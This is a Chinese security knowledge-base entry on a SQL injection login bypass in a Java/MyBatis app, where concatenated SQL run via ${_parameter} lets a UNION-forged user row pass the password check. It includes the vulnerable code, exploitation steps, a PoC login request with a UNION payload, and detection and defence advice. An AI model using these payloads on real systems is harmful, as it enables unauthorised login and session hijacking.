---
id: web-generic-auth-mybatis-dollar-param-login-union-session-bypass
title: 登录 SQL 直接拼接 + MyBatis `${_parameter}` 全语句替换：UNION 伪造 z_user 行通过密码校验并拿到登录会话
type: scenario
domain: web
path: web/generic/auth
technique: login-union-forge-mybatis-dollar-parameter-session
tags:
- java
- mybatis
- sqli
- login-bypass
- union
- session
- code-audit
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1031
  verified_at: '2026-12-10T07:42:40+08:00'
  notes: 已对照原文 40 图逐条核对（img19-23）：GetDBUser 直接拼接 zid/user_id/tel 三个条件，mapper z_user_select_sql 用 ${_parameter} 整句执行（img22 确认），UserLogin 用 StringUtil.CreatePassword(password) 与 db_user.login_password 比较，成功后 SetSessionUser 写入 zuser/zorg/sp/user_messages_list；原文 Burp 实测 UNION payload 返回 302+JSESSIONID（img23，login_password 列 md5 与 password=112233 对应）——UNION 伪造行+任意登录成立；已修正指向被 reject 草稿的悬空 wiki 链接；无 sources/URL/文章ID
url: /docs/web/generic/auth/web-generic-auth-mybatis-dollar-param-login-union-session-bypass/
draft: false
kb_aliases:
- 登录 UNION 任意登录
- MyBatis ${_parameter} 注入
- GetDBUser 拼接注入
- z_user 伪造行
- Java 登录绕过
---

## 一句话结论

系统登录 `UserLogin` 调 `GetDBUser(user_id)`，后者把 `user_id` 直接拼进 `select * from z_user where zid='...' or user_id='...' or tel='...'`，而 MyBatis mapper 用 `${_parameter}` 把整条 SQL 原样执行（等于没有预编译）；在 `user_id` 里注入 `UNION SELECT ...` 伪造一行 `z_user`（把 `login_password` 列填成已知口令的 `CreatePassword()` 结果），即可通过随后的密码比较，`SetSessionUser` 把伪造用户写入 session，完成任意登录并拿到后续接口所需的会话。

## 原理

- **拼接注入**：
  ```java
  String sql = "select * from z_user where zid = '"+userinfo+"' or user_id = '"+userinfo+"' or tel = '"+userinfo+"'";
  List<z_user> userList = sqlSession.selectList("z_user_select_sql", sql);
  ```
  `userinfo` 来自登录表单 `user_id`，单引号未转义。
- **MyBatis `${_parameter}`**：mapper 中 `select id="z_user_select_sql" parameterType="java.lang.String" resultType="...z_user"> <![CDATA[ ${_parameter} ]]> </select>`——用 `${}` 而非 `#{}`，传入的整条 SQL 被直接执行；即使上层换用参数化，这里的 `${}` 也把注入面保留下来。
- **UNION 伪造行**：`select *` 的列数与顺序固定，构造 `user_id= union select <列值...> ...#` 让查询返回一行攻击者可控的记录；其中 `login_password` 列填入目标口令经 `StringUtil.CreatePassword(password)` 计算出的值（或在 `password` 参数一侧配合已知值），使 `jia_password.equals(db_user.getLogin_password())` 成立。
- **会话落地**：登录成功后 `SetSessionUser(request, db_user, orgid)` 把 `zuser`（z_user 对象）、`zorg`、`sp`、`user_messages_list` 写入 session；后续拦截器只检查 `zuser` 是否存在，因此该会话可访问所有登录后接口（报表新增、SpEL 解析等）。
- **原文实测**：`POST /UserLogin`，`user_id= union select 1,2,3,...,1,1#&password=112233&orgid=1` 返回 302 并 `Set-Cookie: JSESSIONID=...`，重定向 `/main`，证明伪造行通过校验。
- **为什么是「任意登录」而非仅报错**：攻击者不需要知道真实用户口令——只要 UNION 行里的 `login_password` 与提交 `password` 的派生值一致即可；也可选一个真实存在的 `user_id` 但覆盖其 `login_password` 列。

## 触发条件

- 登录接口把用户名/手机号直接拼进 SQL（或 MyBatis mapper 使用 `${}` 执行整条语句）。
- 查询结果用于登录判定（密码比较/存在性判断），且比较逻辑可被 UNION 行满足。
- 登录接口自身不在拦截器白名单之外的限制内（通常登录页本就无需会话）。
- 数据库为 MySQL/MSSQL 等支持 UNION 的类型；`#`/`-- ` 注释可用。

## 利用步骤

1. 抓登录请求：`POST /UserLogin`，参数 `user_id`、`password`、`orgid`。
2. 用 `user_id=1'` 等测试报错/布尔差异，确认注入点与注释符（MySQL `#`/`-- `）。
3. 确定 `z_user` 列数：`user_id=1' order by N#` 递增，或直接按源码/报错构造 UNION。
4. 构造 UNION 行：把 `login_password` 列填为 `StringUtil.CreatePassword(<已知password>)` 的等价值（可用系统自身的注册/改密接口生成，或已知算法复算）；其余列填合法类型值。
5. 发送 `user_id= union select ...#&password=<已知password>&orgid=1`，应返回 302 `Set-Cookie: JSESSIONID=...` 并跳转 `/main`。
6. 带该 Cookie 访问登录后接口（如报表/管理功能），确认会话有效；需要更高权限时优先 UNION 伪造管理员 `user_id`。

## PoC

```http
POST /UserLogin HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

user_id= union select 1,2,3,4,5,6,7,8,9,'admin','<CreatePassword(112233) 等价值>',... ,1,1#&password=112233&orgid=1
```

```http
HTTP/1.1 302
Set-Cookie: JSESSIONID=...; Path=/; HttpOnly
Location: /main
```

（列数与列值顺序需按 `z_user` 实际结构对齐；原文实测用一长串数字列加 `1,1` 收尾。）

## 变体与关联

- 变体：若 UNION 被过滤，可尝试布尔/时间盲注确认列，或改用 `or 1=1` 结合已知账号；`${}` 在其它查询（报表/列表）中的注入面同理。
- 关联：[[web-generic-sqli-whitelisted-runsql-endpoint-unauth-arbitrary-sql]]（同系统未授权 SQL 接口，可直接读 `z_user` 辅助构造）；登录后 SpEL 注入见 [[web-java-expression-spel-injection-to-rce]]。
- 边界：登录 SQL 使用 `#{}` 预编译且无其它 `${}`、密码比较使用不可控随机盐/外部认证、或 UNION 列数无法对齐时失效。

## 检测与防御

- 检测：登录请求 `user_id` 含 `union`、`order by`、注释符与引号；登录接口返回 302 但用户名在库中不存在；同一 IP 短时间大量登录尝试。
- 防御：登录查询使用 `#{}` 参数化并删除所有 `${}` 拼接；用户名/手机号做格式白名单；密码比较使用恒定时间函数与强哈希；登录接口加验证码/速率限制与异常告警。
